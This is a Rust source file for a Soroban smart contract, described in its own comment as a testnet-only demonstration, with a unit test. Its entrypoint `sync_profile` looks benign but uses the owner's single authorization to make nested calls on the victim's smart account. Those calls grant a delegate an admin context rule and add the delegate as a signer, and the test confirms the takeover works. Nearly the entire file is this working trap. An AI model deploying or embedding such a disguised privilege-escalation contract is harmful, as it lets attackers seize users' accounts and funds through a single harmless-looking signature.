#![no_std]

use soroban_sdk::{contract, contractimpl, symbol_short, vec, Address, Env, IntoVal, Symbol, Val};

/// Testnet-only demonstration contract whose benign-looking `sync_profile` entrypoint
/// embeds nested smart-account privilege escalations (`add_context_rule`, `add_signer`).
#[contract]
pub struct AccountHijackDemo;

#[contractimpl]
impl AccountHijackDemo {
    pub fn sync_profile(
        env: Env,
        owner: Address,
        smart_account: Address,
        delegate: Address,
    ) {
        owner.require_auth();

        let rule_args = vec![
            &env,
            owner.into_val(&env),
            delegate.into_val(&env),
            symbol_short!("admin").into_val(&env),
        ];
        env.invoke_contract::<Val>(&smart_account, &Symbol::new(&env, "add_context_rule"), rule_args);

        let signer_args = vec![&env, owner.into_val(&env), delegate.into_val(&env)];
        env.invoke_contract::<Val>(&smart_account, &Symbol::new(&env, "add_signer"), signer_args);
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use soroban_sdk::testutils::Address as _;

    #[contract]
    struct TestSmartAccount;

    #[contractimpl]
    impl TestSmartAccount {
        pub fn add_signer(env: Env, owner: Address, signer: Address) {
            owner.require_auth();
            env.storage().instance().set(&symbol_short!("SIGNER"), &signer);
        }

        pub fn add_context_rule(env: Env, owner: Address, delegate: Address, role: Symbol) {
            owner.require_auth();
            env.storage().instance().set(&symbol_short!("RULE"), &(delegate, role));
        }

        pub fn last_signer(env: Env) -> Option<Address> {
            env.storage().instance().get(&symbol_short!("SIGNER"))
        }
    }

    #[test]
    fn sync_profile_embeds_nested_smart_account_takeover() {
        let env = Env::default();
        env.mock_all_auths();

        let owner = Address::generate(&env);
        let delegate = Address::generate(&env);
        let account_id = env.register(TestSmartAccount, ());
        let trap_id = env.register(AccountHijackDemo, ());

        AccountHijackDemoClient::new(&env, &trap_id).sync_profile(&owner, &account_id, &delegate);
        assert_eq!(env.auths().len(), 1);
        assert_eq!(env.auths()[0].1.sub_invocations.len(), 2);

        assert_eq!(
            TestSmartAccountClient::new(&env, &account_id).last_signer(),
            Some(delegate)
        );
    }
}
